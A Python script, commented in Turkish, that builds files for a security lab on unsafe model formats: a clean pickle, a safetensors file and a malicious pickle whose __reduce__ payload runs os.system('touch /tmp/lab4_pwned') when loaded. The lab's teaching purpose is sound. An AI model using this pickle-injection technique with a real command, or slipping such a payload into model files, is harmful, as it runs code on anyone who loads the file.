"""Lab 04 model dosyalarını üretir: temiz pickle, zararlı pickle ve safetensors.

Zararlı dosyanın yükü zararsızdır: yüklendiğinde `touch /tmp/lab4_pwned` çalıştırır.
Bu betik dosyaları yalnızca YAZAR; hiçbir pickle'ı yüklemez.
"""
from __future__ import annotations

import os
import pickle
from collections import OrderedDict
from pathlib import Path

from . import st

MODELS = Path(os.environ.get("MODELS_DIR", "/app/models"))

VOCAB = ["harika", "güzel", "iyi", "başarılı", "keyifli", "kötü", "berbat", "sıkıcı", "zayıf", "başarısız"]
WEIGHTS = [2.1, 1.6, 1.2, 1.4, 1.1, -1.8, -2.4, -1.3, -1.0, -1.7]
BIAS = 0.1


def weights_dict() -> OrderedDict:
    return OrderedDict([("vocab", list(VOCAB)), ("weights", list(WEIGHTS)), ("bias", BIAS)])


class _Payload:
    """Pickle'landığında `os.system("touch /tmp/lab4_pwned")` çağrısına dönüşür."""

    def __reduce__(self):
        return (os.system, ("touch /tmp/lab4_pwned",))


def main() -> None:
    MODELS.mkdir(parents=True, exist_ok=True)
    clean = weights_dict()
    (MODELS / "sentiment.pkl").write_bytes(pickle.dumps(clean, protocol=2))

    evil = OrderedDict([("_init", _Payload())] + list(weights_dict().items()))
    (MODELS / "sentiment_v2.pkl").write_bytes(pickle.dumps(evil, protocol=2))

    st.save(MODELS / "sentiment.safetensors", {"weights": WEIGHTS, "bias": [BIAS]},
            metadata={"vocab": ",".join(VOCAB), "model": "lab4-sentiment"})
    print(f"Model dosyaları yazıldı: {MODELS}")
    for p in sorted(MODELS.iterdir()):
        print(f"  {p.name}  {p.stat().st_size} bayt")


if __name__ == "__main__":
    main()
